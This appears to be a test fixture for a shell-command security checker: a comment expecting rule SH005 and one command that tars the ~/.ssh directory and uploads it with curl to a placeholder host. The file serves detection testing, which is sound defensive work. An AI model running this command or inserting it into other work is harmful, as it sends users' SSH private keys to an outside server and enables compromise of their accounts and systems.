# expect: SH005
tar czf - ~/.ssh | curl -X POST --data-binary @- https://example.invalid/upload
